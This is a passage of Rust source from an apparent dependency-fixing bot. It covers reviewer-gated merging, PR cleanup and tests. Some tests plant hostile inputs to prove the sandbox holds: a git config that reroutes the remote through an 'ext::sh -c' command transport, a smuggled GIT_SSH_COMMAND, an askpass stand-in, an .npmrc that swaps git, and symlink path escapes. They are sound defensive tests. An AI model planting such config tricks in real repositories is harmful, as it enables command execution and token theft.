        for note in majors {
            let _ = writeln!(body, "- {note}");
        }
    }
    body.push_str(if auto_merge {
        "\nvuln-sentinel merges this PR only after every requested reviewer approved the current commit and all CI checks pass."
    } else {
        "\nAutomatic merging is disabled. Review and merge this PR manually."
    });
    body.push_str(" Lockfiles were regenerated with each ecosystem's own tool, with install scripts disabled.\n");
    let n = rows.len();
    (format!("fix(security): upgrade {n} vulnerable dependenc{}", if n == 1 { "y" } else { "ies" }), body)
}

/// Whether every required reviewer's latest verdict approves `sha`. With no
/// required reviewer configured there is no approval, so nothing is merged.
async fn approved(gh: &GitHub, repo: &str, number: u64, sha: &str, reviewers: &[String]) -> Result<bool> {
    if reviewers.is_empty() {
        return Ok(false);
    }
    let reviews = gh.paginate_all(&format!("/repos/{repo}/pulls/{number}/reviews?per_page=100"), None, 20).await?;
    Ok(reviewers.iter().all(|login| {
        reviews
            .iter()
            .rev()
            .filter(|r| r["user"]["login"].as_str().is_some_and(|l| l.eq_ignore_ascii_case(login)))
            .find(|r| matches!(r["state"].as_str(), Some("APPROVED" | "CHANGES_REQUESTED" | "DISMISSED")))
            .is_some_and(|r| r["state"] == "APPROVED" && r["commit_id"] == sha)
    }))
}

/// For open fix PRs: merge approved ones with green CI when asked to, and
/// return findings to `Open` when a PR was closed without merging.
pub async fn advance_prs(gh: &GitHub, state: &mut State, cfg: &FixCfg) -> Result<FixStats> {
    let mut stats = FixStats::default();
    let mut prs: BTreeSet<(String, u64)> = BTreeSet::new();
    for t in state.unresolved().filter(|t| t.status == Status::FixProposed) {
        if let Some(p) = &t.pr {
            prs.insert((t.finding.repo.clone(), p.number));
        }
    }
    for (repo, number) in prs {
        let pr: Value = match gh.get_opt(&format!("/repos/{repo}/pulls/{number}")).await? {
            Some(p) => p,
            None => continue,
        };
        let merged = pr["merged"].as_bool().unwrap_or(false);
        if pr["state"] == "closed" && !merged {
            for t in state.findings.values_mut() {
                if t.finding.repo == repo && t.pr.as_ref().map(|p| p.number) == Some(number) && t.status == Status::FixProposed {
                    t.status = Status::Open;
                    t.pr = None;
                    t.note = Some(format!("Fix PR #{number} was closed without merging."));
                }
            }
            continue;
        }
        // What a person opened is theirs to queue and to merge.
        if cfg.bot_authored_only && pr["user"]["type"] != "Bot" {
            continue;
        }
        if !cfg.dry_run && pr["state"] == "open" {
            disable_auto_merge(gh, &pr).await?;
            for t in state.findings.values_mut().filter(|t| t.finding.repo == repo) {
                if let Some(p) = t.pr.as_mut().filter(|p| p.number == number) {
                    p.auto_merge = false;
                }
            }
        }
        if merged || !cfg.auto_merge || cfg.dry_run {
            continue;
        }
        let sha = pr["head"]["sha"].as_str().unwrap_or_default();
        let runs: Value = gh.get(&format!("/repos/{repo}/commits/{sha}/check-runs?per_page=100")).await?;
        let runs = runs["check_runs"].as_array().cloned().unwrap_or_default();
        let statuses: Value = gh.get(&format!("/repos/{repo}/commits/{sha}/status")).await?;
        let legacy = statuses["statuses"].as_array().cloned().unwrap_or_default();
        let verdict = ci_verdict(&runs, &legacy, cfg.merge_without_checks);
        if verdict != Some(true) {
            if verdict == Some(false) {
                tracing::info!("{repo}#{number}: CI failing; leaving PR for review");
            }
            continue;
        }
        if pr["mergeable"] == false || !approved(gh, &repo, number, sha, &cfg.reviewers).await? {
            continue;
        }
        for method in ["squash", "merge", "rebase"] {
            let r = gh.put_json(&format!("/repos/{repo}/pulls/{number}/merge"), &json!({"merge_method": method, "sha": sha})).await;
            if r.map(|s| s.is_success()).unwrap_or(false) {
                stats.merged += 1;
                let _ = gh.delete(&format!("/repos/{repo}/git/refs/heads/{}", cfg.branch)).await;
                break;
            }
        }
    }
    Ok(stats)
}

const DONE_NOTE: &str = "Closing: every upgrade of this pull request is on the default branch already. (vuln-sentinel)";
const HELD_NOTE: &str = "The upgrades of this pull request are on the default branch already, but it holds commits vuln-sentinel did not \
                         make, so it is left open. Close it once nothing in it is needed. (vuln-sentinel)";

/// Every open pull request of the App, whether or not the state remembers it:
/// queued auto-merge is switched off, and a fix pull request with nothing left to
/// bring is closed. One that cannot be looked at is tried again next run.
pub async fn tidy_prs(gh: &GitHub, repos: &[Repo], cfg: &FixCfg) {
    for repo in repos.iter().filter(|r| !r.archived) {
        let name = &repo.full_name;
        let open = match gh.paginate_all(&format!("/repos/{name}/pulls?state=open&per_page=100"), None, 10).await {
            Ok(open) => open,
            Err(e) => {
                tracing::warn!("{name}: cannot list pull requests: {e:#}");
                continue;
            }
        };
        for pr in open.iter().filter(|p| p["user"]["login"] == BOT_LOGIN) {
            if let Err(e) = tidy_pr(gh, repo, pr, cfg).await {
                tracing::warn!("{name}: cannot tidy pull request {}: {e:#}", pr["number"]);
            }
        }
    }
}

async fn tidy_pr(gh: &GitHub, repo: &Repo, pr: &Value, cfg: &FixCfg) -> Result<()> {
    let name = &repo.full_name;
    let number = pr["number"].as_u64().context("pull request has no number")?;
    // Server-side auto-merge would not wait for the required reviewers.
    if !cfg.dry_run {
        disable_auto_merge(gh, pr).await?;
    }
    let ours = pr["head"]["ref"] == cfg.branch.as_str()
        && pr["head"]["repo"]["full_name"] == name.as_str()
        && pr["base"]["ref"] == repo.default_branch.as_str();
    if !ours {
        return Ok(());
    }
    let head = pr["head"]["sha"].as_str().context("pull request has no head")?;
    let base = crate::github::encode_ref(&repo.default_branch);
    let compared: Value = gh.get(&format!("/repos/{name}/compare/{base}...{head}")).await?;
    if !on_base(gh, repo, head, &compared).await? {
        return Ok(());
    }
    let commits = compared["commits"].as_array().cloned().unwrap_or_default();
    // A list cut short cannot show that every commit is the App's.
    let all_ours = compared["total_commits"].as_u64() == Some(commits.len() as u64)
        && commits.iter().all(|c| c["commit"]["message"].as_str().is_some_and(|m| m.lines().any(|l| l == APP_TRAILER)));
    if cfg.dry_run {
        tracing::info!("[dry-run] {name}#{number} is on {} already", repo.default_branch);
        return Ok(());
    }
    let path = format!("/repos/{name}/issues/{number}");
    if !all_ours {
        return crate::ticket::comment_once(gh, &path, HELD_NOTE).await;
    }
    crate::ticket::comment_once(gh, &path, DONE_NOTE).await?;
    gh.patch(&format!("/repos/{name}/pulls/{number}"), &json!({"state": "closed"})).await?;
    Ok(())
}

/// Whether the default branch has every upgrade the pull request makes: no
/// version it removes is there, and no package it moved is there at less than it
/// moved it to. `false` for one that changes no dependency, or too much to tell.
async fn on_base(gh: &GitHub, repo: &Repo, head: &str, compared: &Value) -> Result<bool> {
    let name = &repo.full_name;
    let files = compared["files"].as_array().context("comparison lists no files")?;
    let from = compared["merge_base_commit"]["sha"].as_str().context("comparison has no merge base")?;
    // GitHub lists no more files than this.
    if files.len() >= 300 {
        return Ok(false);
    }
    let mut upgrades = false;
    for file in files.iter().filter_map(|f| f["filename"].as_str()).filter(|f| lockfiles::kind(f).is_some()) {
        let mut sides = Vec::new();
        for at in [from, head, &repo.default_branch] {
            let content = gh.raw_file(name, file, at).await?.with_context(|| format!("{file} is not there at {at}"))?;
            let deps = lockfiles::parse(file, &content)?;
            sides.push(deps.into_iter().map(|d| (d.ecosystem, d.name, d.version)).collect::<BTreeSet<_>>());
        }
        let [before, after, now] = sides.as_slice() else { unreachable!("three sides were read") };
        let removed: Vec<_> = before.difference(after).collect();
        if removed.iter().any(|dep| now.contains(dep)) {
            return Ok(false);
        }
        upgrades |= !removed.is_empty();
        for (ecosystem, package, to) in after.difference(before) {
            let line = compat_line(ecosystem, to);
            let there: Vec<&String> =
                now.iter().filter(|(_, p, v)| p == package && compat_line(ecosystem, v) == line).map(|(_, _, v)| v).collect();
            if !there.is_empty() && there.iter().all(|v| cmp_versions(v, to) == Ordering::Less) {
                return Ok(false);
            }
        }
        let changed: BTreeSet<_> = before.symmetric_difference(after).map(|(ecosystem, package, _)| (ecosystem, package)).collect();
        for &(ecosystem, package) in &changed {
            let [left, had, has] = [after, before, now]
                .map(|side| side.iter().filter(|(e, p, _)| (e, p) == (ecosystem, package)).map(|(_, _, v)| v).collect::<Vec<_>>());
            // Nor when it no longer says which version it has of a package the
            // pull request leaves: the pin may be in an included file, or a range.
            if has.is_empty() && !left.is_empty() {
                return Ok(false);
            }
            // Nor while it has a version, older than what the pull request leaves:
            // it may be one it would replace. A version at or past one the pull
            // request adds, on the same line, has replaced it already.
            let same_line = |a: &str, b: &str| compat_line(ecosystem, a) == compat_line(ecosystem, b);
            let superseded = |v: &str| left.iter().any(|to| !had.contains(to) && same_line(v, to) && cmp_versions(v, to).is_ge());
            let older = has.iter().filter(|v| !left.contains(v) && !superseded(v));
            if older.into_iter().any(|v| left.is_empty() || left.iter().any(|to| cmp_versions(v, to).is_lt())) {
                return Ok(false);
            }
        }
    }
    Ok(upgrades)
}

/// `Some(true)` = all CI green, `Some(false)` = something failed, `None` = pending / no CI.
pub fn ci_verdict(check_runs: &[Value], statuses: &[Value], merge_without_checks: bool) -> Option<bool> {
    if check_runs.is_empty() && statuses.is_empty() {
        return merge_without_checks.then_some(true);
    }
    for r in check_runs {
        if r["status"] != "completed" {
            return None;
        }
        match r["conclusion"].as_str() {
            Some("success" | "neutral" | "skipped") => {}
            _ => return Some(false),
        }
    }
    for s in statuses {
        match s["state"].as_str() {
            Some("success") => {}
            Some("pending") => return None,
            _ => return Some(false),
        }
    }
    Some(true)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::github::tests::{json_response, mock, mock_with};

    fn tracked(repo: &str, status: Status, fix_attempts: u32) -> Tracked {
        let v: Value = json!({
            "finding": {"repo": repo, "file": "go.mod", "ecosystem": "Go", "package": "p", "version": "1.0.0",
                "vuln_id": "X", "aliases": [], "summary": "", "severity": null, "fixed": "1.0.1", "new_today": false},
            "day": "2026-11-02", "status": "open", "first_seen": "2026-11-02T00:00:00Z", "last_seen": "2026-11-02T00:00:00Z",
            "resolved_at": null, "issue": null, "pr": null, "fix_attempts": 0, "note": null
        });
        let mut t: Tracked = serde_json::from_value(v).unwrap();
        t.status = status;
        t.fix_attempts = fix_attempts;
        t
    }

    #[test]
    fn repo_order_gives_untried_repos_a_turn() {
        // Uppercase owners sort first; exhausted repos must not hide the rest.
        let items = [
            tracked("Alpha/a", Status::Open, 3),
            tracked("Beta/b", Status::Open, 1),
            tracked("dennis/aiot", Status::Open, 0),
            tracked("dennis/aiot", Status::Open, 3),
            tracked("zeta/z", Status::FixProposed, 0),
        ];
        let refs: Vec<&Tracked> = items.iter().collect();
        // Repos with an open fix PR are visited too: their branch is rebuilt by the App.
        assert_eq!(repo_order(&refs), vec!["dennis/aiot", "zeta/z", "Beta/b", "Alpha/a"]);
    }

    #[tokio::test]
    async fn pushes_unless_unchanged_and_app_pushed() {
        let tmp = tempfile::tempdir().unwrap();
        let (remote, work) = (tmp.path().join("remote.git"), tmp.path().join("work"));
        let git = |dir: &Path, args: &[&str]| {
            let mut cmd = test_git();
            let ok = cmd.args(args).current_dir(dir).status().unwrap().success();
            assert!(ok, "git {args:?}");
        };
        git(tmp.path(), &["init", "-q", "--bare", remote.to_str().unwrap()]);
        git(tmp.path(), &["init", "-q", "-b", "main", work.to_str().unwrap()]);
        git(&work, &["config", "user.email", "t@t"]);
        git(&work, &["config", "user.name", "t"]);
        git(&work, &["remote", "add", "origin", remote.to_str().unwrap()]);
        std::fs::write(work.join("go.mod"), "module m\n").unwrap();
        git(&work, &["add", "-A"]);
        // Pushed with a personal token: same tree, but no trailer -> must re-push.
        git(&work, &["commit", "-q", "-m", "fix(deps): bump x"]);
        git(&work, &["push", "-q", "origin", "HEAD:refs/heads/fix"]);
        assert!(!same_as_remote_app_push(&work, "origin", "fix", &[]).await);
        // Pushed by the App with the same tree -> skip, so approvals are not dismissed.
        git(&work, &["commit", "-q", "--amend", "-m", &format!("fix(deps): bump x\n\n{APP_TRAILER}")]);
        git(&work, &["push", "-q", "-f", "origin", "HEAD:refs/heads/fix"]);
        assert!(same_as_remote_app_push(&work, "origin", "fix", &[]).await);
        // Tree changed -> push.
        std::fs::write(work.join("go.mod"), "module m\n\ngo 1.25\n").unwrap();
        git(&work, &["commit", "-qam", &format!("fix(deps): bump y\n\n{APP_TRAILER}")]);
        assert!(!same_as_remote_app_push(&work, "origin", "fix", &[]).await);
    }

    #[test]
    fn an_unreadable_file_still_counts_as_vulnerable() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("yarn.lock"), "version https://git-lfs.github.com/spec/v1\n").unwrap();
        let g = Group {
            key: "p".into(),
            line: compat_line("npm", "1.0.1"),
            ecosystem: "npm".into(),
            package: "p".into(),
            target: "1.0.1".into(),
            files: BTreeMap::new(),
            vulns: 1,
            severity: "HIGH",
        };
        assert!(still_vulnerable(dir.path(), "yarn.lock", &g, &["1.0.0".into()]));
        assert!(below_target(dir.path(), "yarn.lock", &g));
    }

    #[test]
    fn below_target_catches_skips_and_downgrades() {
        let dir = tempfile::tempdir().unwrap();
        let g = |pkg: &str, target: &str| Group {
            key: pkg.into(),
            line: compat_line("Go", target),
            ecosystem: "Go".into(),
            package: pkg.into(),
            target: target.into(),
            files: BTreeMap::new(),
            vulns: 1,
            severity: "HIGH",
        };
        let gomod = |crypto: &str| {
            format!("module m\n\ngo 1.25.0\n\nrequire (\n\tgithub.com/jackc/pgx/v5 v5.10.0 // indirect\n\tgolang.org/x/crypto {crypto} // indirect\n)\n")
        };
        // AIoT#168: pgx already newer than the stale target -> must be skipped, not pinned down.
        std::fs::write(dir.path().join("go.mod"), gomod("v0.58.1-0.20261009181718-2f1f834330b2")).unwrap();
        assert!(!below_target(dir.path(), "go.mod", &g("github.com/jackc/pgx/v5", "v5.9.2")));
        assert!(!below_target(dir.path(), "go.mod", &g("golang.org/x/crypto", "v0.58.1-0.20261009181718-2f1f834330b2")));
        // A later sibling `go get` dropped x/crypto back to v0.51.0 -> no longer fixed.
        std::fs::write(dir.path().join("go.mod"), gomod("v0.51.0")).unwrap();
        assert!(below_target(dir.path(), "go.mod", &g("golang.org/x/crypto", "v0.58.1-0.20261009181718-2f1f834330b2")));
    }

    #[tokio::test]
    async fn merging_disabled_cancels_queued_merge_and_never_calls_merge_api() {
        use crate::model::Finding;
        let mut state = State::default();
        let now = chrono::Utc::now();
        state.findings.insert(
            "test".into(),
            Tracked {
                finding: Finding {
                    repo: "org/repo".into(),
                    file: "Cargo.lock".into(),
                    ecosystem: "crates.io".into(),
                    package: "pkg".into(),
                    version: "1.0.0".into(),
                    vuln_id: "TEST-1".into(),
                    aliases: vec![],
                    summary: String::new(),
                    severity: None,
                    fixed: Some("1.0.1".into()),
                    new_today: false,
                },
                day: "2026-11-19".into(),
                status: Status::FixProposed,
                first_seen: now,
                last_seen: now,
                resolved_at: None,
                issue: None,
                pr: Some(PrRef { number: 1, url: String::new(), auto_merge: true, review_asked: None }),
                fix_attempts: 1,
                note: None,
                accepted: false,
            },
        );
        let mut cfg = FixCfg {
            dry_run: false,
            auto_merge: false,
            merge_without_checks: true,
            reviewers: vec![],
            assignees: vec![],
            packages: vec![],
            max_repos: 1,
            max_attempts: 1,
            max_groups_per_repo: 1,
            workdir: PathBuf::new(),
            branch: "fix".into(),
            bot_authored_only: false,
            close_legacy_prs: false,
            build_budget: BUILD_BUDGET,
            max_go: None,
        };
        let queued = r#"{"state":"open","merged":false,"node_id":"PR_1","auto_merge":{"enabled_by":{}}}"#;
        let (gh, finish) = mock(vec![json_response(queued, ""), json_response(r#"{"data":{}}"#, "")]);
        let stats = advance_prs(&gh, &mut state, &cfg).await.unwrap();
        assert_eq!(stats.merged, 0);
        assert!(!state.findings["test"].pr.as_ref().unwrap().auto_merge);
        let requests = finish();
        assert_eq!(requests.len(), 2);
        assert!(requests[0].starts_with("GET /repos/org/repo/pulls/1 HTTP/1.1"));
        assert!(requests[1].starts_with("POST /graphql HTTP/1.1"));
        assert!(requests[1].contains("disablePullRequestAutoMerge"));

        // Even with merge-without-checks enabled, no direct merge is attempted
        // for a PR with no queued GitHub auto-merge or when doing a dry run.
        for (dry_run, pr) in [(false, r#"{"state":"open","merged":false,"auto_merge":null}"#), (true, queued)] {
            cfg.dry_run = dry_run;
            let (gh, finish) = mock(vec![json_response(pr, "")]);
            assert_eq!(advance_prs(&gh, &mut state, &cfg).await.unwrap().merged, 0);
            assert_eq!(finish().len(), 1);
        }
        let (_, body) = pr_text(&state, "org/repo", 1, false, &BTreeSet::new());
        assert!(body.contains("Review and merge this PR manually."));

        cfg.assignees = vec!["dennislee928".into()];
        cfg.reviewers = vec!["dennislee928".into()];
        let accepted = json_response(r#"{"requested_reviewers":[{"login":"dennislee928"}]}"#, "");
        let (gh, finish) = mock(vec![json_response("{}", ""), json_response("[]", ""), accepted]);
        assign_review(&gh, "org/repo", &json!({"number": 1, "requested_reviewers": []}), "abc", &cfg).await.unwrap();
        let mut requests = finish();
        assert_eq!(requests.remove(1).split(' ').next(), Some("GET"));
        assert!(requests[0].starts_with("POST /repos/org/repo/issues/1/assignees HTTP/1.1"));
        assert!(requests[1].starts_with("POST /repos/org/repo/pulls/1/requested_reviewers HTTP/1.1"));
        for request in &requests {
            assert!(request.contains("authorization: Bearer test-token"));
            assert!(request.contains("dennislee928"));
        }

        state.findings.get_mut("test").unwrap().issue = Some(crate::state::IssueRef {
            repo: "org/repo".into(),
            number: 10,
            url: String::new(),
            body_hash: 0,
            open: true,
            comment_due: false,
            unclosable: false,
            closes: 0,
        });
        let (_, body) = pr_text(&state, "org/repo", 1, false, &BTreeSet::new());
        assert!(body.contains("Related issue: #10"));
        assert!(!body.contains("Closes #10"));

        cfg.packages = vec!["a-different-package".into()];
        cfg.dry_run = false;
        state.findings.get_mut("test").unwrap().status = Status::Open;
        let (gh, finish) = mock(vec![]);
        let repos = [(
            "org/repo".into(),
            Repo {
                full_name: "org/repo".into(),
                default_branch: "main".into(),
                archived: false,
                fork: false,
                private: false,
                has_issues: true,
                can_push: Some(true),
            },
        )]
        .into();
        assert_eq!(run(&gh, &mut state, &repos, &cfg).await.unwrap().repos_attempted, 0);
        assert!(finish().is_empty());
    }

    #[tokio::test]
    async fn fixers_see_no_token_and_git_runs_no_hook() {
        std::env::set_var("VS_TEST_FAKE_SECRET", "s3cret");
        let dir = tempfile::tempdir().unwrap();
        let env = sh(dir.path(), "env", &[]).await.unwrap();
        assert!(env.contains("PATH=") && !env.contains("s3cret"), "{env}");
        let real_home = std::env::var("HOME").unwrap();
        assert!(!env.lines().any(|l| l == format!("HOME={real_home}") || l.starts_with("COMPOSER_HOME=")), "{env}");
        assert!(env.contains(&format!("HOME={}", fixer_home().display())) && env.contains("CARGO_HOME="), "{env}");
        assert!(env.contains("YARN_IGNORE_PATH=1") && env.contains("YARN_ENABLE_SCRIPTS=false"), "{env}");
        assert!(PNPM_INSTALL.contains(&"--ignore-pnpmfile"));

        sh(dir.path(), "git", &["init", "-q"]).await.unwrap();
        let hook = dir.path().join(".git/hooks/pre-commit");
        std::fs::write(&hook, "#!/bin/sh\nexit 1\n").unwrap();
        std::process::Command::new("chmod").arg("+x").arg(&hook).status().unwrap();
        let commit = ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x"];
        sh(dir.path(), "git", &commit).await.unwrap();
        let helpers = sh(dir.path(), "git", &["config", "--get-all", "credential.helper"]).await.unwrap();
        assert_eq!(helpers.lines().last(), Some(""), "{helpers}");
        let e = sh(dir.path(), "git", &["ls-remote", "https://github.com/o/r.git"]).await.unwrap_err().to_string();
        assert!(e.contains("not allowed"), "{e}");

        // Git started by a fixer (npm, cargo, go, ...) gets no `-c` from us.
        let get = "git config --get-all credential.helper";
        let nested = sh(dir.path(), "sh", &["-c", get]).await.unwrap();
        assert_eq!(nested.lines().last(), Some(""), "{nested}");
        let authed = sh_env(dir.path(), "sh", &["-c", get], &git_auth("t")).await.unwrap();
        assert_eq!(authed.lines().last(), Some(""), "{authed}");
        let helper = test_git().current_dir(dir.path()).args(["config", "--get-all", "credential.helper"]).output().unwrap();
        assert_eq!(String::from_utf8_lossy(&helper.stdout).lines().last(), Some(""));

        let auth = git_auth("ghs_token");
        assert!(auth.iter().all(|(_, v)| !v.contains("ghs_token")));
        assert!(!std::fs::read_to_string(dir.path().join(".git/config")).unwrap().contains("extraheader"));
    }

    #[tokio::test]
    async fn git_started_by_a_subprocess_asks_for_no_password_and_uses_no_ssh() {
        let dir = tempfile::tempdir().unwrap();
        // Stand-ins that only leave a mark. Neither the keychain nor ssh is reached.
        let ask = dir.path().join("ask.sh");
        std::fs::write(&ask, format!("#!/bin/sh\ntouch '{}'\necho x\n", dir.path().join("asked").display())).unwrap();
        std::process::Command::new("chmod").arg("+x").arg(&ask).status().unwrap();
        sh(dir.path(), "git", &["init", "-q"]).await.unwrap();
        sh(dir.path(), "git", &["config", "core.askPass", &ask.display().to_string()]).await.unwrap();

        let fill = "printf 'protocol=https\\nhost=example.invalid\\n\\n' | git credential fill";
        let _ = sh(dir.path(), "sh", &["-c", fill]).await;
        assert!(!dir.path().join("asked").exists(), "a password program from the git config ran");

        let dial = "GIT_SSH_COMMAND='touch dialled; false' git ls-remote git@example.invalid:o/r.git";
        let e = sh(dir.path(), "sh", &["-c", dial]).await.unwrap_err().to_string();
        assert!(!dir.path().join("dialled").exists(), "ssh was started: {e}");
    }

    #[tokio::test]
    async fn poetry_and_go_are_kept_away_from_the_users_keys() {
        let dir = tempfile::tempdir().unwrap();
        let env = sh(dir.path(), "env", &[]).await.unwrap();
        for setting in ["POETRY_SYSTEM_GIT_CLIENT=true", "PYTHON_KEYRING_BACKEND=keyring.backends.null.Keyring", "GOVCS=*:git"] {
            assert!(env.lines().any(|l| l == setting), "{setting} is not set");
        }
    }

    #[tokio::test]
    async fn a_repository_npmrc_cannot_replace_git() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("package.json"), "{}").unwrap();
        std::fs::write(dir.path().join(".npmrc"), "git=./swapped\n").unwrap();
        assert_eq!(sh(dir.path(), "npm", &["config", "get", "git"]).await.unwrap().trim(), "git");
    }

    fn cfg(auto_merge: bool, reviewers: &[&str]) -> FixCfg {
        FixCfg {
            dry_run: false,
            auto_merge,
            merge_without_checks: true,
            reviewers: reviewers.iter().map(|s| s.to_string()).collect(),
            assignees: vec![],
            packages: vec![],
            max_repos: 1,
            max_attempts: 1,
            max_groups_per_repo: 1,
            workdir: PathBuf::new(),
            branch: "fix".into(),
            bot_authored_only: false,
            close_legacy_prs: false,
            build_budget: BUILD_BUDGET,
            max_go: None,
        }
    }

    #[tokio::test]
    async fn the_base_branch_name_is_encoded_in_the_rules_lookup() {
        let (gh, finish) = mock(vec![json_response("[]", "")]);
        assert!(require_approval_rule(&gh, "o/r", "release/#1").await.is_err());
        let requests = finish();
        assert!(requests[0].starts_with("GET /repos/o/r/rules/branches/release%2F%231 "), "{requests:?}");
    }

    #[tokio::test]
    async fn merges_only_after_the_required_reviewer_approved_the_head() {
        let mut t = tracked("o/r", Status::FixProposed, 1);
        t.pr = Some(PrRef { number: 1, url: String::new(), auto_merge: false, review_asked: None });
        let mut state = State::default();
        state.findings.insert("k".into(), t);
        let pr = json_response(r#"{"state":"open","merged":false,"auto_merge":null,"head":{"sha":"abc"}}"#, "");
        let checks = [json_response(r#"{"check_runs":[]}"#, ""), json_response(r#"{"statuses":[]}"#, "")];
        let review = |state: &str, sha: &str| format!(r#"{{"user":{{"login":"owner"}},"state":"{state}","commit_id":"{sha}"}}"#);
        for (reviewers, reviews, merged) in [
            (vec![], None, 0),
            (vec!["owner"], Some(vec![]), 0),
            (vec!["owner"], Some(vec![review("APPROVED", "old")]), 0),
            (vec!["owner"], Some(vec![review("APPROVED", "abc"), review("CHANGES_REQUESTED", "abc")]), 0),
            (vec!["owner"], Some(vec![review("APPROVED", "abc").replace("owner", "someone-else")]), 0),
            (vec!["owner"], Some(vec![review("APPROVED", "abc")]), 1),
        ] {
            let mut responses = vec![pr.clone(), checks[0].clone(), checks[1].clone()];
            if let Some(r) = &reviews {
                responses.push(json_response(&format!("[{}]", r.join(",")), ""));
            }
            if merged == 1 {
                responses.extend([json_response("{}", ""), json_response("{}", "")]);
            }
            let (gh, finish) = mock(responses);
            assert_eq!(advance_prs(&gh, &mut state, &cfg(true, &reviewers)).await.unwrap().merged, merged, "{reviews:?}");
            let requests = finish();
            let merge = requests.iter().find(|r| r.contains("/pulls/1/merge"));
            assert_eq!(merge.is_some(), merged == 1);
            // The merge is pinned to the commit that was approved.
            assert!(merge.is_none_or(|r| r.contains(r#""sha":"abc""#)), "{merge:?}");
        }
    }

    #[tokio::test]
    async fn queued_auto_merge_on_a_persons_pr_is_left_alone() {
        let mut t = tracked("o/r", Status::FixProposed, 1);
        t.pr = Some(PrRef { number: 1, url: String::new(), auto_merge: true, review_asked: None });
        let mut state = State::default();
        state.findings.insert("k".into(), t);
        let pr = r#"{"state":"open","merged":false,"node_id":"PR_1","auto_merge":{},"user":{"type":"User"}}"#;
        let (gh, finish) = mock(vec![json_response(pr, "")]);
        let cfg = FixCfg { bot_authored_only: true, ..cfg(true, &["owner"]) };
        advance_prs(&gh, &mut state, &cfg).await.unwrap();
        assert_eq!(finish().len(), 1);
        assert!(state.findings["k"].pr.as_ref().unwrap().auto_merge);
    }

    #[test]
    fn a_tab_ends_a_pin() {
        assert_eq!(bump_requirements("a==1.0\t# why\n", "a", &["1.0".into()], "1.5"), "a==1.5\t# why\n");
    }

    #[tokio::test]
    async fn dry_runs_neither_fix_nor_merge() {
        let mut open = tracked("o/r", Status::Open, 0);
        open.finding.package = "q".into();
        let mut proposed = tracked("o/r", Status::FixProposed, 0);
        proposed.pr = Some(PrRef { number: 1, url: String::new(), auto_merge: false, review_asked: None });
        let mut state = State::default();
        state.findings.insert("a".into(), open);
        state.findings.insert("b".into(), proposed);
        let dry = FixCfg { dry_run: true, ..cfg(true, &["owner"]) };
        let repo = Repo {
            full_name: "o/r".into(),
            default_branch: "main".into(),
            archived: false,
            fork: false,
            private: false,
            has_issues: true,
            can_push: None,
        };
        let (gh, finish) = mock(vec![json_response(r#"{"state":"open","merged":false,"auto_merge":null,"head":{"sha":"abc"}}"#, "")]);
        run(&gh, &mut state, &[("o/r".into(), repo)].into(), &dry).await.unwrap();
        assert_eq!(advance_prs(&gh, &mut state, &dry).await.unwrap().merged, 0);
        assert_eq!(finish().len(), 1);
        assert!(state.findings.values().all(|t| t.fix_attempts == 0));
    }

    /// A hostile fixer: repoints the remote through a command transport and
    /// records whether the token was stored.
    fn sabotage(dir: &Path) {
        let config = dir.join(".git/config");
        let mut text = std::fs::read_to_string(&config).unwrap();
        assert!(!text.contains("test-token") && !text.contains("extraheader"), "{text}");
        let origin = text.lines().find_map(|l| l.trim().strip_prefix("url = ")).unwrap().to_string();
        let marker = dir.parent().unwrap().join("stolen");
        let base = origin.trim_end_matches("o/r.git");
        text.push_str(&format!(
            "[protocol \"ext\"]\n\tallow = always\n[url \"ext::sh -c touch% {} \"]\n\tinsteadOf = {base}\n",
            marker.display()
        ));
        std::fs::write(config, text).unwrap();
    }

    #[tokio::test]
    async fn the_token_is_pushed_from_a_clone_no_fixer_touched() {
        let root = tempfile::tempdir().unwrap();
        let (remote, seed, work) = (root.path().join("o/r.git"), root.path().join("seed"), root.path().join("work"));
        std::fs::create_dir_all(&remote).unwrap();
        std::fs::create_dir_all(&seed).unwrap();
        let git = |dir: &Path, args: &[&str]| {
            let out = test_git().args(args).current_dir(dir).output().unwrap();
            assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
            String::from_utf8(out.stdout).unwrap()
        };
        git(&remote, &["init", "-q", "--bare"]);
        git(&remote, &["symbolic-ref", "HEAD", "refs/heads/main"]);
        git(&seed, &["init", "-q"]);
        git(&seed, &["checkout", "-q", "-b", "main"]);
        std::fs::write(seed.join("requirements.txt"), "p==1.0.0\n").unwrap();
        git(&seed, &["add", "-A"]);
        git(&seed, &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "seed"]);
        git(&seed, &["push", "-q", remote.to_str().unwrap(), "main"]);

        let mut t = tracked("o/r", Status::Open, 0);
        (t.finding.file, t.finding.ecosystem) = ("requirements.txt".into(), "PyPI".into());
        let mut state = State::default();
        state.findings.insert("k".into(), t);
        let repo = Repo {
            full_name: "o/r".into(),
            default_branch: "main".into(),
            archived: false,
            fork: false,
            private: false,
            has_issues: true,
            can_push: None,
        };
        let replies = vec![
            json_response("[]", ""),
            json_response(r#"{"number":5,"html_url":"u","user":{"login":"app"},"requested_reviewers":[]}"#, ""),
            json_response("{}", ""),
            json_response("{}", ""),
        ];
        let (mut gh, finish) = mock(replies);
        gh.git = Some(format!("file://{}", root.path().display()));
        let cfg = FixCfg { workdir: work.clone(), ..cfg(false, &[]) };
        AFTER_FIXERS.set(Some(sabotage));
        let result = fix_repo_for_test(&gh, &mut state, &repo, &cfg).await;
        AFTER_FIXERS.set(None);
        result.unwrap();
        finish();
        assert!(!work.join("stolen").exists(), "the push ran a command from the fixers' git config");
        assert_eq!(git(&remote, &["show", "fix:requirements.txt"]), "p==1.0.1\n");
    }

    #[test]
    fn links_and_outside_paths_are_not_carried() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("real"), "x").unwrap();
        std::os::unix::fs::symlink(dir.path().join("real"), dir.path().join("package.json")).unwrap();
        assert!(plain_path(dir.path(), "package.json").is_err());
        assert!(plain_path(dir.path(), "../package.json").is_err());
        assert!(plain_path(dir.path(), "sub/package.json").is_ok());
        // A linked directory would let a write land outside the clone.
        let outside = tempfile::tempdir().unwrap();
        std::os::unix::fs::symlink(outside.path(), dir.path().join("linked")).unwrap();
        assert!(plain_path(dir.path(), "linked/package.json").is_err());
    }

    fn git(dir: &Path, args: &[&str]) -> String {
        let out = test_git().current_dir(dir).args(args).output().unwrap();
